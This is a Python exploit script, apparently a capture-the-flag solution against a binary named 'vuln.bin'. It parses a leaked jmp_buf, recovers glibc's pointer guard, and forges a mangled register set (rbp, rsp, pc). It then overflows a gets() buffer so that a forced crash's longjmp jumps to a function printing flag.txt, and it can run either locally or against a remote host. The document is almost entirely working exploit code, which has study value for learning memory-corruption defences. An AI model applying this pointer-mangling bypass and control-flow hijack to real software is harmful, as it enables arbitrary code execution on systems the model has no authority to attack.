import socket, struct, subprocess, sys, time

FLAG_FN = 0x401246      # function that fopen()s flag.txt, prints it, exit(0)
PC_RET  = 0x40166a      # return address of _setjmp() call in main

def rol(x, n): return ((x << n) | (x >> (64 - n))) & 0xffffffffffffffff
def ror(x, n): return ((x >> n) | (x << (64 - n))) & 0xffffffffffffffff
def mangle(v, g): return rol(v ^ g, 0x11)

class Conn:
    def __init__(self, mode, host=None, port=None):
        if mode == "local":
            self.p = subprocess.Popen(["./ld-linux-x86-64.so.2", "--library-path", ".", "./vuln.bin"],
                                      stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
            self.fin, self.fout = self.p.stdin, self.p.stdout
            self.sock = None
        else:
            self.sock = socket.create_connection((host, port), timeout=15)
            self.fout = self.sock.makefile("rb")
            self.fin = None
    def recvuntil(self, tok):
        buf = b""
        while not buf.endswith(tok):
            c = self.fout.read(1)
            if not c: break
            buf += c
        return buf
    def send(self, data):
        if self.sock: self.sock.sendall(data)
        else: self.fin.write(data); self.fin.flush()

def main():
    if len(sys.argv) > 1 and sys.argv[1] == "remote":
        host, port = sys.argv[2], int(sys.argv[3])
        c = Conn("remote", host, port)
    else:
        c = Conn("local")

    # 1. leak: the debug dump prints the 200-byte jmp_buf as hex
    c.recvuntil(b"Debug information: ")
    hexdump = c.recvuntil(b"\n").strip()
    leak = bytes.fromhex(hexdump.decode())
    assert len(leak) == 200, len(leak)
    m_rbp = struct.unpack("<Q", leak[8:16])[0]
    m_rsp = struct.unpack("<Q", leak[48:56])[0]
    m_pc  = struct.unpack("<Q", leak[56:64])[0]

    # 2. recover pointer guard, then real rsp
    guard = ror(m_pc, 0x11) ^ PC_RET
    rsp_real = ror(m_rsp, 0x11) ^ guard
    print(f"[+] guard = {guard:#x}  rsp = {rsp_real:#x}")

    # 3. forge jmp_buf: pc -> flag fn, rsp 16-aligned+8 (function-entry alignment)
    new_rsp = ((rsp_real - 0x200) & ~0xf) + 8
    for rbp_val in range(0x1000, 0x2000, 8):
        if b"\n" not in struct.pack("<Q", mangle(rbp_val, guard)): break
    rsp_m = mangle(new_rsp, guard)
    pc_m  = mangle(FLAG_FN, guard)
    rbp_m = mangle(rbp_val, guard)
    payload = b"A" * 0x40                      # pad 0x4040e0 -> 0x404120 (jmp_buf)
    payload += struct.pack("<Q", 0)            # rbx
    payload += struct.pack("<Q", rbp_m)        # rbp (mangled)
    payload += struct.pack("<QQQQ", 0, 0, 0, 0)  # r12-r15
    payload += struct.pack("<Q", rsp_m)        # rsp (mangled)
    payload += struct.pack("<Q", pc_m)         # pc  (mangled)
    assert b"\n" not in payload[:-0] and len(payload) == 0x80, hex(len(payload))

    # 4. play: overflow the report gets, then "idk" x3 -> fnptr = 1 -> SIGSEGV -> longjmp
    c.recvuntil(b"Write a quick report about the state of the program: ")
    c.send(payload + b"\n")
    for _ in range(3):
        c.recvuntil(b"Do you want to play a game? (yes/no) ")
        c.send(b"idk\n")
    out = c.recvuntil(b"}") if False else c.fout.read(4096) if c.sock is None else c.sock.recv(4096)
    time.sleep(0.5)
    print(out.decode(errors="replace"))

main()
